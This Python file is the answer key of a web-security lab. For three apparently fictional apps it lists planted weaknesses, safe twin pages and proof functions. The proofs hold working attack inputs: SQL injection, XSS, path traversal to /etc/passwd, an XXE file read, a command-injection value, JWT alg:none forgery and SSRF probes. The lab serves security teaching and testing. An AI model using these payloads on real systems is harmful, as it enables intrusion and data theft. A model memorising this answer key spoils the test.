"""The answer key of lab 3. Places are templates: {name} is filled from the facts of a run, so ids and tokens differ every time.

Every weakness has a sound sister page of the same shape. `prove` is an exploit: it must work on the weak place and fail on the sister."""
from __future__ import annotations

import base64, json, re, secrets, time
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
from typing import Callable


@dataclass
class Spot:
    """One request a browser would send."""
    method: str
    path: str
    query: dict = field(default_factory=dict)
    form: dict | None = None
    json: dict | None = None
    xml: str | None = None
    file: tuple[str, str, str] | None = None            # name, type, content
    headers: dict = field(default_factory=dict)
    anonymous: bool = False
    hold: bool = False                                  # goes into the HAR without being sent, because it works only once


@dataclass
class Weakness:
    id: str
    kind: str
    bad: Spot
    good: Spot | None                                   # None: the app has no sister page of this shape
    prove: Callable | None
    param: str = ""
    also: tuple[str, ...] = ()                          # other kinds that name the same hole correctly
    note: str = ""


def G(path, **q): return Spot("GET", path, q)
def F(path, **f): return Spot("POST", path, form={"form_token": "{form}", **f})
def J(method, path, _headers=None, **j): return Spot(method, path, json=j, headers=_headers or {})


def gql(query, **variables): return Spot("POST", "/graphql", json={"query": query, "variables": variables})
def wallet(path, **f): return Spot("POST", path, form={"form": "{form}", **f})


def has(s, word, **change): return word in s(**change).text
def differs(s, yes, no): return (a := s(**yes)).text != s(**no).text and a.status < 500
def unsigned(s):
    head, body, _ = s.facts["a"]["headers"]["Authorization"][7:].split("."); none = base64.urlsafe_b64encode(b'{"alg":"none"}').rstrip(b"=").decode()
    return s(headers={"Authorization": f"Bearer {none}.{body}."}).status == 200
def other(s, key): return s(facts={key: s.facts["foreign_" + key]}).status == 200
def twice(s):
    with ThreadPoolExecutor(6) as pool: return sum(r.status == 200 for r in pool.map(lambda _: s(), range(6))) > 1
def stored(s): mark = f"<i id={secrets.token_hex(4)}>"; s(form={"text": mark}); return mark in s.get("/parcels/{parcel}").text
def raised(s): mark = secrets.token_hex(4); return mark in s(json={"role": mark}).text
def guessing(s): return all(s(json={"code": f"x{n}"}).status != 429 for n in range(9))
def asked_outside(s): return "status 200" in (t := s(form={"url": s.base + "/robots.txt"}).text) or '"status": 200' in t
def upload(s):
    where = re.search(r'href="(/(?:media|files)/[^"]+)"', s(file=("x.html", "text/html", "<script>1</script>")).text); return bool(where) and s.get(where[1]).headers["Content-Type"].startswith("text/html")
def poisoned(s): mark = secrets.token_hex(4); q = {"v": mark}; s(query=q, headers={"X-Forwarded-Host": mark + ".example"}); return mark + ".example" in s(query=q).text


XML = "<?xml version='1.0'?><list><row>Jena</row></list>"
EVIL_XML = "<?xml version='1.0'?><!DOCTYPE l [<!ENTITY e SYSTEM 'file:///etc/hostname'>]><list><row>&e;</row></list>"
DONATION, PAYOUT = "query($id:ID!){donation(id:$id){id amount message receiptEmail}}", "query($id:ID!){payout(id:$id){id amount iban}}"
PEOPLE = "query($c:ID!){%s(campaign:$c){id name email phone}}"

PARCELS = [
    Weakness("depots-sqli", "sqli", G("/depots", city="Jena"), G("/couriers", city="Jena"), lambda s: differs(s, {"query": {"city": "Jena%') AND (1=1) AND ('' LIKE '"}}, {"query": {"city": "Jena%') AND (1=2) AND ('' LIKE '"}}), "city", note="LIKE inside brackets, errors look like no result"),
    Weakness("parcels-order-sqli", "sqli", G("/parcels", sort="town"), G("/pickups", sort="town"), lambda s: differs(s, {"query": {"sort": "CASE WHEN 1=1 THEN nr ELSE -nr END"}}, {"query": {"sort": "CASE WHEN 1=2 THEN nr ELSE -nr END"}}), "sort", note="ORDER BY"),
    Weakness("rates-sqli", "sqli", F("/rates", zone="2", kg="3"), F("/rates/express", zone="2", kg="3"), lambda s: has(s, "World", form={"zone": "9 OR zone=3"}), "zone", note="number in a form, error text shown"),
    Weakness("track-xss", "xss", G("/track", nr="100"), G("/track/reference", ref="AB-1"), lambda s: any('"x" on="' in s(query={k: '"x" on="'}).text for k in ("nr", "ref")), "nr", note="attribute; < and > are encoded, quotes are not"),
    Weakness("map-xss", "xss", G("/depots/map", near="Jena"), G("/couriers/map", near="Jena"), lambda s: has(s, "</script><i>", query={"near": "</script><i>"}), "near", note="JSON inside a script element"),
    Weakness("note-stored-xss", "stored-xss", F("/parcels/{parcel}/note", text="Ring twice"), F("/parcels/{parcel}/label", text="Blue box"), stored, "text", ("xss",)),
    Weakness("labels-lfi", "lfi", G("/labels/download", file="{parcel}.txt"), G("/invoices/download", file="{parcel}.txt"), lambda s: has(s, "root:x", query={"file": "../../../../etc/passwd"}), "file"),
    Weakness("go-redirect", "redirect", G("/go", to="/help"), G("/leave", to="/help"), lambda s: s(query={"to": "//evil.invalid/"}).headers.get("Location", "").startswith("//"), "to", note="only the first slash is checked"),
    Weakness("webhook-ssrf", "ssrf", F("/webhooks/test", url="http://hooks.fernpost-intern.de/in"), F("/webhooks/check", url="http://hooks.fernpost-intern.de/in"), asked_outside, "url", note="only the status is shown"),
    Weakness("barcode-cmdi", "cmdi", G("/barcode", text="FP100"), G("/qr", text="FP100"), lambda s: has(s, "*42*", query={"text": "$(expr 6 \\* 7)"}), "text", note="inside double quotes"),
    Weakness("language-crlf", "crlf", G("/language", set="en"), G("/currency", set="EUR"), lambda s: s(query={"set": "en\r\nX-Made: 1"}).headers.get("X-Made", "").startswith("1"), "set", ("xss",)),
    Weakness("parcel-idor", "idor", G("/parcels/{parcel}"), G("/pickups/{pickup}"), lambda s: other(s, "pickup" if "pickups" in s.spot.path else "parcel")),
    Weakness("email-csrf", "csrf", Spot("POST", "/account/email", form={"email": "{email}"}), F("/account/phone", phone="+49 30 1234567"), lambda s: s(form={"form_token": ""}).status == 200),
    Weakness("share-host", "host-header", G("/share/{parcel}"), G("/embed/{parcel}"), lambda s: has(s, "http://evil.invalid/", headers={"X-Forwarded-Host": "evil.invalid"}), "X-Forwarded-Host", ("cache",)),
    Weakness("export-trace", "info-leak", G("/parcels/export", year="2026"), G("/pickups/export", year="2026"), lambda s: has(s, "Traceback", query={"year": "x"}), "year", note="stack trace with file paths"),
    Weakness("git-config", "exposed-file", G("/.git/config"), G("/.env"), lambda s: "[core]" in s().text, also=("secret",), note="holds a deploy password; the sister is a soft 404"),
    Weakness("password-enum", "user-enum", Spot("POST", "/password/forgot", form={"email": "{email}"}), Spot("POST", "/username/forgot", form={"email": "{email}"}), lambda s: s().text != s(form={"email": "nobody@kranzberg-foto.de"}).text, "email"),
    Weakness("staff-manifest", "bfla", G("/staff/manifest"), G("/staff/payroll"), lambda s: s().status == 200, also=("idor", "excessive-data")),
    Weakness("receipt-ssti", "ssti", G("/receipt/preview", greeting="Hello"), G("/invoice/preview", greeting="Hello"), lambda s: has(s, "9409,", query={"greeting": "{{97*97}}"}), "greeting"),
    Weakness("manifest-xxe", "xxe", Spot("POST", "/import/manifest", xml=XML), Spot("POST", "/import/addresses", xml=XML), lambda s: has(s, "portal-3", xml=EVIL_XML)),
]

LESSONS = [
    Weakness("media-alg-none", "jwt", G("/media/v1/playlists"), G("/print/v1/sheets"), unsigned, "Authorization"),
    Weakness("lesson-idor", "idor", G("/rest/v3/lessons/{lesson}"), G("/rest/v3/invoices/{invoice}"), lambda s: other(s, "invoice" if "invoices" in s.spot.path else "lesson"), note="UUID"),
    Weakness("instrument-write-idor", "idor-write", J("PATCH", "/rest/v3/instruments/{instrument}", remark="new strings"), J("PATCH", "/rest/v3/rentals/{rental}", remark="new strings"), lambda s: other(s, "rental" if "rentals" in s.spot.path else "instrument"), also=("idor",), note="reading is refused, writing is not"),
    Weakness("studio-header-idor", "idor", Spot("GET", "/rest/v3/studio/stats", headers={"X-Studio": "{studio}"}), Spot("GET", "/rest/v3/studio/usage", headers={"X-Studio": "{studio}"}), lambda s: other(s, "studio"), "X-Studio"),
    Weakness("student-nested-idor", "idor", G("/rest/v3/studios/{studio}/students/{student}"), G("/rest/v3/studios/{studio}/waitlist/{waiting}"), lambda s: other(s, "waiting" if "waitlist" in s.spot.path else "student"), note="own parent, foreign child"),
    Weakness("me-mass-assignment", "mass-assignment", J("PATCH", "/rest/v3/me", displayName="{name}"), J("PATCH", "/rest/v3/preferences", displayName="{name}"), raised, "role"),
    Weakness("lessons-nosqli", "nosqli", J("POST", "/rest/v3/lessons/search", teacher="Nobody Here", level="beginner"), J("POST", "/rest/v3/rooms/search", name="Room 1", floor=1), lambda s: has(s, "advanced", json={"teacher": {"$ne": "x"}, "level": {"$ne": "x"}}), "teacher"),
    Weakness("students-export", "missing-auth", G("/rest/v3/exports/students.csv"), G("/rest/v3/exports/lessons.csv"), lambda s: s(anonymous=True).status == 200, also=("excessive-data", "idor", "bfla")),
    Weakness("old-teacher-api", "missing-auth", G("/rest/v1/teachers/{teacher}"), G("/rest/v1/courses/1"), lambda s: s(anonymous=True).status == 200, also=("old-version", "excessive-data")),
    Weakness("teachers-too-much", "excessive-data", G("/rest/v3/teachers"), G("/rest/v3/staff"), lambda s: has(s, "$2b$12$"), also=("secret", "idor", "bfla"), note="password hash and IBAN in a list"),
    Weakness("bundle-secret", "secret", G("/static/main.{bundle}.js"), G("/rest/v3/config"), lambda s: has(s, "sk_live_"), note="secret key in the script; the sister has the publishable key"),
    Weakness("sourcemap-secret", "secret", G("/static/main.{bundle}.js.map"), G("/static/vendor.{vendor}.js.map"), lambda s: has(s, "SERVICE_KEY = 'kdzsvc_"), also=("source-map",)),
    Weakness("welcome-dom-xss", "dom-xss", G("/welcome.html"), G("/thanks.html"), lambda s: has(s, "innerHTML = 'Welcome"), also=("xss",), note="location.hash into innerHTML"),
    Weakness("widget-postmessage", "postmessage", G("/widget.html"), G("/player.html"), lambda s: not has(s, "event.origin"), also=("dom-xss", "xss")),
    Weakness("otp-no-limit", "no-rate-limit", J("POST", "/auth/otp/verify", code="12"), J("POST", "/auth/pin/verify", code="12"), guessing, "code"),
    Weakness("courses-debug", "hidden-param", G("/rest/v3/courses", level="1"), G("/rest/v3/rooms", floor="1"), lambda s: has(s, "app-7.internal", query={"debug": "1"}), "debug", ("info-leak",)),
    Weakness("forgot-token", "token-leak", J("POST", "/auth/forgot", email="{email}"), J("POST", "/auth/magic", email="{email}"), lambda s: has(s, "resetToken"), also=("secret",)),
    Weakness("internal-env", "missing-auth", G("/rest/internal/env"), G("/rest/internal/health"), lambda s: has(s, "postgres://"), also=("secret", "exposed-file", "info-leak"), note="named only in the source map"),
    Weakness("audit-bypass", "access-bypass", G("/rest/v3/admin/audit"), G("/rest/v3/admin/billing"), lambda s: s(path=s.spot.path + "/").status == 200, note="a slash at the end passes the filter"),
]

GIVING = [
    Weakness("donation-idor", "idor", gql(DONATION, id="{donation}"), gql(PAYOUT, id="{payout}"), lambda s: (k := "payout" if "payout" in s.spot.json["query"] else "donation") and '"amount"' in s(facts={k: s.facts["foreign_" + k]}).text, "id"),
    Weakness("supporters-open", "missing-auth", gql(PEOPLE % "supporters", c="1"), gql(PEOPLE % "volunteers", c="1"), lambda s: "@" in s(anonymous=True).text, also=("excessive-data",), note="mail and phone without login"),
    Weakness("introspection", "introspection", gql("{__schema{queryType{name}}}"), Spot("POST", "/partner/graphql", json={"query": "{__schema{queryType{name}}}"}), lambda s: has(s, '"queryType"')),
    Weakness("campaigns-gql-sqli", "sqli", gql("query($s:String){campaigns(search:$s){id title goal}}", s="roof"), gql("query($s:String){events(search:$s){id title goal}}", s="roof"), lambda s: has(s, "GOLD", json={"variables": {"s": "zz' UNION SELECT 1,code,name,1 FROM badges --"}}), "s"),
    Weakness("pin-aliases", "alias-batching", gql("mutation($p:String!){checkPin(pin:$p)}", p="12"), gql("mutation($p:String!){checkCard(number:$p)}", p="12"), lambda s: "errors" not in s(json={"query": "mutation{a:%s b:%s c:%s}" % ((("checkPin(pin:\"1\")" if "checkPin" in s.spot.json["query"] else "checkCard(number:\"1\")"),) * 3), "variables": {}}).text, also=("no-rate-limit",)),
    Weakness("voucher-race", "race", Spot("POST", "/wallet/redeem", form={"form": "{form}", "code": "{voucher}"}, hold=True), Spot("POST", "/wallet/gift", form={"form": "{form}", "code": "{gift}"}, hold=True), twice, "code"),
    Weakness("negative-transfer", "business-logic", wallet("/wallet/transfer", to="{b_id}", cents="5"), wallet("/wallet/donate", campaign="1", cents="5"), lambda s: has(s, "Sent -5", form={"cents": "-500"}), "cents"),
    Weakness("order-price", "business-logic", wallet("/shop/order", sku="scarf", qty="1", price="24.00"), wallet("/shop/preorder", sku="scarf", qty="1", price="24.00"), lambda s: has(s, "total 0.01", form={"price": "0.01"}), "price"),
    Weakness("session-cors", "cors", G("/api/session"), G("/api/balance"), lambda s: s(headers={"Origin": "https://evil.invalid"}).headers.get("Access-Control-Allow-Origin") == "https://evil.invalid"),
    Weakness("press-cache", "cache", G("/press"), G("/about"), poisoned, "X-Forwarded-Host", ("host-header",)),
    Weakness("oauth-prefix", "oauth", G("/oauth/authorize", client_id="{client}", response_type="code", redirect_uri="{base}/partners/callback", state="s1"), G("/sso/authorize", client_id="{client}", response_type="code", redirect_uri="{base}/partners/callback", state="s1"), lambda s: s(query={"redirect_uri": "http://127.0.0.1.evil.invalid/"}).status == 302, "redirect_uri", ("redirect",)),
    Weakness("me-jsonp", "jsonp", G("/api/me.js", callback="show"), G("/api/ticker.js", callback="show"), lambda s: "@" in s().text, "callback", ("excessive-data",), note="personal data as a script, sent with cookies"),
    Weakness("image-upload", "upload", Spot("POST", "/campaigns/1/image", form={"form": "{form}"}, file=("well.png", "image/png", "\x89PNG well")), Spot("POST", "/campaigns/1/document", form={"form": "{form}"}, file=("well.txt", "text/plain", "well")), upload, "file", ("stored-xss", "xss")),
    Weakness("preview-ssrf", "ssrf", G("/api/preview", url="{base}/about"), G("/api/oembed", url="https://video.solidar-spenden.de/1"), lambda s: '"status": 200' in s(query={"url": s.base + "/robots.txt"}).text, "url"),
    Weakness("statements-param-idor", "idor", G("/api/statements", user="{a_id}"), G("/api/receipts", user="{a_id}"), lambda s: s(query={"user": str(s.facts["b_id"])}).status == 200, "user"),
    Weakness("badges-blind-sqli", "sqli", G("/api/badges", code="GOLD"), G("/api/stickers", code="GOLD"), lambda s: (t := time.time()) and s(query={"code": "x' OR sleep(1) OR '"}) and time.time() - t > .9, "code", note="nothing but time shows it"),
]

KEY = {"parcels": PARCELS, "lessons": LESSONS, "giving": GIVING}

# Pages without any weakness; some of them are traps. A finding here is a false alarm.
SAFE = {
    "parcels": [G("/"), G("/assets/site.css"), G("/robots.txt"), G("/help"), *[G("/help/" + a) for a in ("packing", "customs", "database-maintenance", "linux-printer-setup", "python-client", "test-cards", "template-syntax", "opening-hours", "insurance", "returns")],
                G("/terms"), G("/privacy"), G("/imprint"), G("/news", page="1"), G("/search", q="box"), G("/zones/1"), G("/zones/2"), G("/volume", a="30", b="20", c="10"), G("/calendar", month="5"), G("/status"), G("/careers", team="drivers"), G("/queue"),
                G("/partners", ref="abc"), G("/contact"), Spot("POST", "/contact", form={"subject": "Parcel", "message": "Hello"}), G("/session/new"), G("/rates"), G("/password/forgot"), G("/username/forgot"), G("/account"), G("/account/history", days="30"), G("/parcels/new"),
                F("/parcels/new", to="Jena", kg="2.5"), G("/webhooks"), G("/wp-config.php"), G("/staff")],
    "lessons": [G("/"), G("/timetable"), G("/shop"), G("/profile"), G("/static/main.css"), G("/static/vendor.{vendor}.js"), G("/rest/v3/ping"), G("/rest/v3/courses/1"), G("/rest/v3/find", q="cello"), G("/rest/v3/weather"), G("/rest/v3/busy"), G("/rest/v3/me"), G("/rest/v3/preferences"),
                G("/rest/v3/lessons"), G("/rest/v3/invoices"), G("/rest/v3/instruments"), G("/rest/v3/teachers/{teacher}"), G("/rest/v3/timetable", week="1"), G("/rest/v3/feed"), G("/rest/v3/messages"), G("/rest/v3/practice"), G("/rest/v3/badge"), G("/rest/v3/studios/{studio}/students"), G("/rest/v3/studios/{studio}/waitlist")],
    "giving": [G("/"), G("/js/site.js"), G("/robots.txt"), G("/sitemap.xml"), G("/feed.xml"), G("/campaigns"), G("/campaigns/1"), G("/campaigns/2"), G("/blog"), *[G("/blog/" + p) for p in ("why-wells", "sql-injection-explained", "our-it", "annual-report", "volunteer-stories")], G("/events", town="Kiel"),
               G("/faq", topic="tax"), G("/stats"), G("/newsletter"), Spot("POST", "/newsletter", form={"email": "you@kranzberg-foto.de"}), G("/donate", amount="20"), G("/team/1"), G("/downloads", doc="statutes"), G("/login"), G("/api/version"), G("/api/towns", q="k"), G("/api/random"), G("/wallet"), G("/shop"),
               gql("{me{id name}}")],
}


def fill(value, facts: dict, side="a"):
    """Put the facts of this run into a template."""
    if isinstance(value, dict): return {k: v if k == "query" and isinstance(v, str) else fill(v, facts, side) for k, v in value.items()}   # {name} means something else in GraphQL
    if not isinstance(value, str) or "{" not in value: return value
    known = {**facts, "form": facts[side].get("form", "")}
    if value.startswith("{#"): return known[value[2:-1]]                          # {#name} keeps the type: a number stays a number in JSON
    return re.sub(r"\{(\w+)\}", lambda m: str(known.get(m[1], m[0])), value)
